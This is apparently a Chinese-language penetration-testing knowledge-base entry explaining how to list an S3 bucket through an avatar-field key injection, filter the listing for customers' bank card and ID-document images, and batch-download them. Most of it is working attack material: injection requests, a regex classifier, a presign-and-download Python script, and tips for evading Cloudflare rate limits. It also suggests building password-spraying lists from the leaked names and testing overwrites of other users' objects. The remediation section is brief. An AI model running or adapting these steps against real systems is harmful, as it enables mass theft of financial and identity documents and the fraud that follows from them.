# S3 桶内实名银行卡/证件影像的批量定位与外带（KYC 数据面）

> 本条不重复「怎么拿到桶的读权限」。读能力见：
> - KB #503 `s3-presigned-url-object-key-to-listbucket-root-listing`：**任意已登录业务账号** + avatar 键注入 → 桶根预签名 → ListBucket 1000 键 + 任意对象读；
> - KB #512 `s3-public-read-object-business-report-xlsx-account-precheck`：**匿名**对象级公开读。
>
> 本条增量：**1000 条键里怎么一眼认出"这是实名银行卡/证件"，以及怎么成对/批量取证**。本类桶常把前端素材、运营报表、用户 KYC 上传混在一个前缀下，键名即元数据。

## 一句话

业务把用户上传的卡片/证件图直接存进前端静态资源桶，键名格式为
`<13 位毫秒时间戳>-<真实姓名>[ 空格]<卡种>.<ext>` 或 `<时间戳>-<姓名>-m|-v.<ext>`（m/v = 证件正面/反面）。
一旦获得该桶的列举/读取能力，就能按命名规则离线把 KYC 影像从海量素材里筛出来，逐张签出下载。

## 前置条件

- 已具备桶读能力（任一即可）：
  - 任意已登录业务账号 + 头像/logo/附件字段对象键注入（KB #503）；
  - 桶对象级匿名可读 + 已知键（KB #512）；
- 目标把**用户上传的 KYC/证件/银行卡**与前端静态资源放在同一桶或同一可列举前缀（本类目标的典型错误）。
- 出网 IP 未被 Cloudflare 限速（连续取 1000 个对象会触发 403 / SSL EOF）。

## 复现步骤

### 1) 取得对象键清单

按 KB #503 执行（本例实测 1000 键、`IsTruncated=true`，预签名覆盖完整 query 无法翻页）：

```http
POST /portal/organization/update-user-profile HTTP/1.1
Host: gateway.example.com
Cookie: access_token=<REDACTED>
Content-Type: application/json

{"avatar":"/"}
```

```http
GET /organization/user/profile HTTP/1.1
Host: gateway.example.com
Cookie: access_token=<REDACTED>
```
→ `data.avatar` 即桶根预签名 URL，原样 GET 得 `<ListBucketResult>`。

### 2) 键名分类（本条的判据核心）

先做全量扩展名统计，再按业务关键词/结构筛：

```python
import json, re, collections

keys = json.load(open("keys.json"))          # 从 ListBucketResult 抽出的 1000 个 <Key>

print(collections.Counter(
    (k.rsplit(".", 1)[-1].lower() if "." in k else "(no-ext)") for k in keys
).most_common())

TS   = r"^1[67]\d{11}-"                       # 13 位毫秒时间戳
IDNT = re.compile(TS + r".*[\.\s](mastercard|visa)\b", re.I)   # 银行卡正面照
PAIR = re.compile(TS + r".*-([mv])\.[a-z]+$", re.I)            # 证件正/反面成对
UUID = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-", re.I)  # 通用头像/素材

bank = [k for k in keys if IDNT.search(k)]
pairs = [k for k in keys if PAIR.search(k)]
avatars = [k for k in keys if UUID.match(k)]
print(len(bank), len(pairs), len(avatars))
```

本例实测分布（可作为同类目标先验）：

| 类别 | 数量 | 形态 | 含义 |
|---|---|---|---|
| `-m/-v` 成对 | 18 / 17 | `1745395545098-<NAME>-m.jpg` / `…-v.jpg` | 同一人多张证件/卡片正反面 |
| mastercard | 55 | `1744609101096-<NAME> mastercard.jpeg`（也有无扩展名） | 银行卡正面照 |
| visa | 167 | `1744609103368-<NAME> visa.jpeg` | 银行卡正面照 |
| UUID 名 | 221 | `0022f911-…-….jpg` | 头像/普通素材，噪声 |
| 13 位时间戳-姓名 图 | 775 | 上述各类的并集 | 用户上传内容为主 |

其他值得单独取证的扩展名（同桶常见）：`php / phtml / exe / zip / ini / xml / pdf / txt / svg / html`。
其中 `.php/.phtml/.ini/.zip` 若可匿名或预签名读取，应作为独立 finding（源码/配置/备份面），本条只负责影像。

### 3) 逐键签出下载

```python
import requests, re, json, time, os

GW   = "https://gateway.example.com"
TOK  = "<REDACTED>"          # 任意已登录业务账号 access_token
S    = requests.Session()
S.cookies.set("access_token", TOK, domain="gateway.example.com")
H    = {"Origin": "https://business.example.com"}

def sign(key):
    r = S.post(f"{GW}/portal/organization/update-user-profile",
               json={"avatar": key}, headers=H, timeout=30)
    r.raise_for_status()
    p = S.get(f"{GW}/organization/user/profile", headers=H, timeout=30).json()
    return p["data"]["avatar"]           # 该键的预签名 GET URL

def grab(key, out):
    url = sign(key)
    r = S.get(url, timeout=60)           # 原样 GET，勿改 path/query
    if r.status_code == 200 and r.content[:2] in (b"\xff\xd8", b"\x89P"):
        open(out, "wb").write(r.content)
        return len(r.content)
    return 0

os.makedirs("kyc", exist_ok=True)
for i, k in enumerate(bank[:3]):          # 取证只取少量样本
    n = grab(k, f"kyc/bank_{i}.bin")
    print(i, n, k[:14] + "-<NAME>")       # 打印时脱敏
    time.sleep(1.5)                       # 防 Cloudflare 限速
```

### 4) 判据

同时满足才算"实名 KYC 影像外泄"：

- HTTP 200，`Content-Type: image/jpeg|image/png`
- 文件魔数 `FF D8 FF`（JPEG）/ `89 50 4E 47`（PNG）——**以内容为准，键名后缀不可信**
  （本例键 `1741423956470-<NAME> mastercard` 无扩展名，实际为 969×1536 PNG）
- 图像为竖版卡片/证件扫描比例（本例统一 969×1536）
- 键名含真实姓名 + `mastercard/visa`，或 `-m/-v` 成对 → 可判定为同一自然人的证件正反面
- 人工（或 OCR 局部）确认画面为银行卡/护照/身份证，而非普通头像

## 常见失败原因

1. **只看到 UUID 名图片就下结论"桶里只有头像"**：KYC 图集中在"13 位时间戳-姓名"命名里，必须先做命名聚类再抽样。
2. **按扩展名过滤**：大量键没有扩展名或后缀写错（`japg` 等），要用 magic 判断类型；下载后再 `file`/`imghdr`。
3. **预签名过期**：`X-Amz-Expires` 很短，签出后立即 GET；批量时逐键重签，不要缓存 URL。
4. **改了 URL**：追加/删除任何 query 参数都会 `403 SignatureDoesNotMatch`。
5. **连续请求被 Cloudflare 拦**：间隔 ≥1–2s、失败退避并轮换出口；单会话高并发会 403 / SSL EOF。
6. **匿名 403 误判为不可读**：桶通常禁止匿名 ListBucket，但签名身份（后台上传角色）往往有 ListBucket/GetObject，路径在 #503 而非匿名访问。
7. **本机 S3 中间层伪造响应**：返回的 XML/图片是 mock；核对 `x-amz-request-id`、`Server: AmazonS3`，必要时直连真实出口。

## 影响与延伸

- **资金/合规级泄露**：持卡人姓名 + 银行卡正面 + 证件正反面，可支撑伪冒开户、支付盗刷、KYC 绕过与社会工程，属高危 PII。
- 与 #503/#512 串联即"列键 → 报表（邮箱/UUID/余额）→ KYC 影像"的完整客户画像，同一自然人可跨三类数据关联。
- 延伸检查：同桶 `.php/.phtml/.ini/.zip` 对象；键名中的姓名可用于生成口令喷洒字典；上传接口若同样由用户可控键签发 PUT，测试覆盖他人对象。
- 处置：桶按业务分域（前端素材 / 运营文档 / KYC 各自独立私有桶 + 独立 IAM），KYC 桶禁止任何浏览端直读，只允许后端短时下载并按访问审计；对所有已泄露对象做影响面清点与通知。

## 附：本次核查产物结构（复用者照此组织）

```
keys.json        # 1000 个 <Key>
all/<i>.bin      # 每个键一个文件（扩展名不可信，用 file 判）
fetch_log.tsv    # 序号 \t HTTP状态 长度 Content-Type \t key
kw_hits.txt      # 关键词命中索引
```
